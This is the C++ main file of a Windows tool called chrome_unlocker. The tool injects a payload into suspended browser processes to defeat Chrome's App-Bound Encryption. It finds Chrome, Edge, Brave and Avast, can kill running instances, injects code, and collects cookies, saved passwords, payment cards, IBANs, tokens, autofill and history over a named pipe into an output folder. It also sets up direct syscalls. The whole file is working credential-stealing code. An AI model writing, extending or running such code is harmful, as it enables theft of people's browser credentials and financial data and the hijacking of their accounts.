// (c) 00nx (forked from @xaitax)
// Licensed under the MIT License. See LICENSE file in the project root for full license information.

#include "../core/common.hpp"
#include "../core/console.hpp"
#include "../sys/internal_api.hpp"
#include "browser_discovery.hpp"
#include "browser_terminator.hpp"
#include "process_manager.hpp"
#include "pipe_server.hpp"
#include "injector.hpp"
#include <iostream>
#include <fstream>
#include <algorithm>

using namespace Injector;

namespace {
    void WriteStatus(bool finished) {
        try {
            std::filesystem::path statusFile = std::filesystem::temp_directory_path() / "abe_status.json";
            std::error_code ec;
            std::filesystem::remove(statusFile, ec);
            std::ofstream out(statusFile, std::ios::trunc);
            if (out) {
                out << "{\"finished\":" << (finished ? "true" : "false") << "}";
            }
        } catch (...) {
        }
    }
}

struct GlobalStats {
    int successful = 0;
    int failed = 0;
    int skipped = 0;
};

void ProcessBrowser(const BrowserInfo& browser, bool verbose, bool fingerprint, bool killFirst,
                    bool jsonOutput, bool txtOutput, const std::filesystem::path& output,
                    const Core::Console& console, GlobalStats& stats) {
    
    console.BrowserHeader(browser.displayName, browser.version);

    try {
        if (killFirst) {
            console.Status("Terminating running browser processes");
            
            BrowserTerminator terminator(console);
            TerminationOptions opts;
            opts.terminateChildren = true;
            opts.waitForExit = true;
            
            auto termStats = terminator.KillByExeName(browser.exeName, opts);
            if (termStats.processesTerminated > 0) {
                std::string pidList;
                for (size_t i = 0; i < termStats.terminatedPids.size(); ++i) {
                    if (i > 0) pidList += ", ";
                    pidList += std::to_string(termStats.terminatedPids[i]);
                }
                console.Debug("  [+] Processes terminated (PID: " + pidList + ")");
            } else {
                console.Debug("  [+] No running processes found");
            }
            Sleep(300);
        }

        console.Status("Creating suspended host process");
        console.Debug("Executable: " + Core::ToUtf8(browser.fullPath));
        ProcessManager procMgr(browser);
        procMgr.CreateSuspended();
        console.Debug("Process created (PID " + std::to_string(procMgr.GetPid()) + ")");

        PipeServer pipe(browser.type);
        pipe.Create();
        console.Debug("IPC pipe established: " + Core::ToUtf8(pipe.GetName()));

        PayloadInjector injector(procMgr, console);
        injector.Inject(pipe.GetName());

        console.Status("Waiting for payload");
        pipe.WaitForClient();
        console.Debug("Payload connected");
        
        console.Status("Extracting browser data");
        pipe.SendConfig(verbose, fingerprint, jsonOutput, txtOutput, output);
        pipe.ProcessMessages(verbose);
        
        auto pStats = pipe.GetStats();
        if (pStats.noAbe) {
            // ABE not enabled - not a failure, just skip
            stats.skipped++;
        } else if (pStats.cookies > 0 || pStats.passwords > 0 || pStats.cards > 0 || pStats.ibans > 0 ||
                   pStats.tokens > 0 || pStats.autofill > 0 || pStats.history > 0) {
            console.Summary(pStats.cookies, pStats.passwords, pStats.cards, pStats.ibans, pStats.tokens,
                           pStats.autofill, pStats.history, pStats.profiles, (output / browser.displayName).string());
            stats.successful++;
        } else {
            console.Warn("No data extracted");
            stats.failed++;
        }
        
        procMgr.Terminate();

    } catch (const std::exception& e) {
        console.Error(std::string(e.what()));
        stats.failed++;
    }
}



int wmain(int argc, wchar_t* argv[]) {

    // -----------------------------
    // Default (Hardcoded) Settings
    // -----------------------------
    bool verbose = false;
    bool fingerprint = false;
    bool killBrowsers = false;
    bool jsonOutput = false;
    bool txtOutput = false;

    // Default: every supported browser
    std::wstring browserFilter;

    // Default output: .\output relative to the current directory
    std::filesystem::path output = std::filesystem::current_path() / "output";

    Core::Console console(false);

    // -----------------------------
    // Argument Parsing (FLAGS ONLY)
    // -----------------------------
    for (int i = 1; i < argc; ++i) {

        std::wstring arg = argv[i];

        if (arg == L"--verbose" || arg == L"-v") {
            verbose = true;
        }
        else if (arg == L"--fingerprint" || arg == L"-f") {
            fingerprint = true;
        }
        else if (arg == L"--kill" || arg == L"-k") {
            killBrowsers = true;
        }
        else if (arg == L"--json" || arg == L"-j") {
            jsonOutput = true;
        }
        else if (arg == L"--txt" || arg == L"-t") {
            txtOutput = true;
        }
        else if (arg == L"--path" || arg == L"-p" || arg == L"--output-path" || arg == L"-o") {
            if (i + 1 >= argc) {
                console.Error("Missing value for " + Core::ToUtf8(arg));
                return 1;
            }
            output = argv[++i];
        }
        else if (arg == L"--browser" || arg == L"-b") {
            if (i + 1 >= argc) {
                console.Error("Missing value for " + Core::ToUtf8(arg));
                return 1;
            }
            browserFilter = argv[++i];
        }
        else if (arg == L"--help" || arg == L"-h") {

            console.Banner();

            std::wcout << L"\n  Usage: chrome_unlocker.exe [options]\n\n";
            std::wcout << L"  Options:\n";
            std::wcout << L"    -v, --verbose      Show detailed output\n";
            std::wcout << L"    -f, --fingerprint  Extract browser fingerprint\n";
            std::wcout << L"    -k, --kill         Kill all browser processes\n";
            std::wcout << L"    -j, --json         Write data as JSON\n";
            std::wcout << L"    -t, --txt          Write data as plain text\n";
            std::wcout << L"    -p, --path <dir>   Custom output directory\n";
            std::wcout << L"    -b, --browser <n>  Only process one browser\n";
            std::wcout << L"                       (chrome, chrome-beta, edge, brave, avast, all)\n";

            std::wcout << L"\n  Mode: Processes ALL browsers unless --browser <n> is given\n";
            std::wcout << L"  Formats: both JSON and TXT unless --json or --txt is given\n";
            std::wcout << L"  Default output: .\\output\n";

            return 0;
        }

        // Positional arg: browser name (backwards compatible)
        else if (!arg.empty() && arg[0] != L'-') {
            browserFilter = arg;
        }
    }

    {
        std::wstring lower = browserFilter;
        std::transform(lower.begin(), lower.end(), lower.begin(), ::towlower);
        if (lower == L"all") browserFilter.clear();
    }

    if (!jsonOutput && !txtOutput) {
        jsonOutput = true;
        txtOutput = true;
    }

    // Resolve relative output paths against the injector's working directory
    // (the injected payload runs with a different working directory).
    {
        std::error_code ec;
        auto absolute = std::filesystem::absolute(output, ec);
        if (!ec) output = absolute;
    }


    // -----------------------------
    // Main Execution
    // -----------------------------
    WriteStatus(false);

    Core::Console mainConsole(verbose);
    mainConsole.Banner();


    if (!Sys::InitApi(verbose)) {
        mainConsole.Error("Syscall initialization failed");
        WriteStatus(true);
        return 1;
    }


    std::filesystem::create_directories(output);

    GlobalStats stats;


    // -----------------------------
    // Process either a single browser or all of them
    // -----------------------------
    std::vector<BrowserInfo> browsers;

    if (!browserFilter.empty()) {
        auto browser = BrowserDiscovery::FindSpecific(browserFilter);
        if (!browser) {
            mainConsole.Error("Browser not found or not supported: " + Core::ToUtf8(browserFilter));
            WriteStatus(true);
            return 1;
        }
        browsers.push_back(*browser);
    } else {
        browsers = BrowserDiscovery::FindAll();
    }

    if (browsers.empty()) {
        mainConsole.Warn("No supported browsers found");
        WriteStatus(true);
        return 0;
    }

    for (const auto& browser : browsers) {

        ProcessBrowser(
            browser,
            verbose,
            fingerprint,
            killBrowsers,
            jsonOutput,
            txtOutput,
            output,
            mainConsole,
            stats
        );
    }

    std::cout << std::endl;
    mainConsole.Info("Finished: " + std::to_string(stats.successful) + " extracted, " +
                     std::to_string(stats.skipped) + " skipped, " +
                     std::to_string(stats.failed) + " failed");
    mainConsole.Info("Output directory: " + output.string());

    WriteStatus(true);
    return stats.failed > 0 && stats.successful == 0 ? 1 : 0;
}
